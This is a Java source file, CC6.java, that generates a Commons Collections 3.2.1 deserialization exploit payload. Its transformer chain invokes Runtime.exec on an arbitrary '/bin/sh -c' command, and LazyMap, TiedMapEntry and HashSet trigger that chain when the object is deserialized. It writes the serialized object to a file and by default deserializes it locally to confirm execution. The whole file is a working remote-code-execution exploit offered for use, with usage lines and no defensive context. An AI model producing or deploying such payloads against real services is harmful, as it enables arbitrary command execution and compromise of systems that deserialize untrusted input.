import java.io.*;
import java.lang.reflect.Field;
import java.util.*;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

// javac -cp commons-collections-3.2.1.jar CC6.java
// java -cp .:<cc-jar> CC6 "<shell cmd>" /tmp/p.ser [nort]
public class CC6 {
  public static void main(String[] a) throws Exception {
    String cmd = a[0], out = a[1];
    boolean noRT = a.length > 2 && "nort".equals(a[2]);
    Transformer[] real = new Transformer[] {
      new ConstantTransformer(Runtime.class),
      new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
      new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
      new InvokerTransformer("exec", new Class[]{String[].class}, new Object[]{new String[]{"/bin/sh","-c",cmd}}),
      new ConstantTransformer(1)
    };
    Transformer inert = new ChainedTransformer(new Transformer[]{ new ConstantTransformer(1) });
    Map inner = new HashMap();
    Map lazy = LazyMap.decorate(inner, inert);
    TiedMapEntry tme = new TiedMapEntry(lazy, "zzk");
    HashSet set = new HashSet(1);
    set.add(tme);
    lazy.clear();
    Field f = ChainedTransformer.class.getDeclaredField("iTransformers");
    f.setAccessible(true); f.set(inert, real);
    ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(out));
    oos.writeObject(set); oos.close();
    System.out.println("WROTE " + out + " bytes=" + new File(out).length());
    if (!noRT) { new ObjectInputStream(new FileInputStream(out)).readObject(); System.out.println("LOCAL_TRIGGERED"); }
  }
}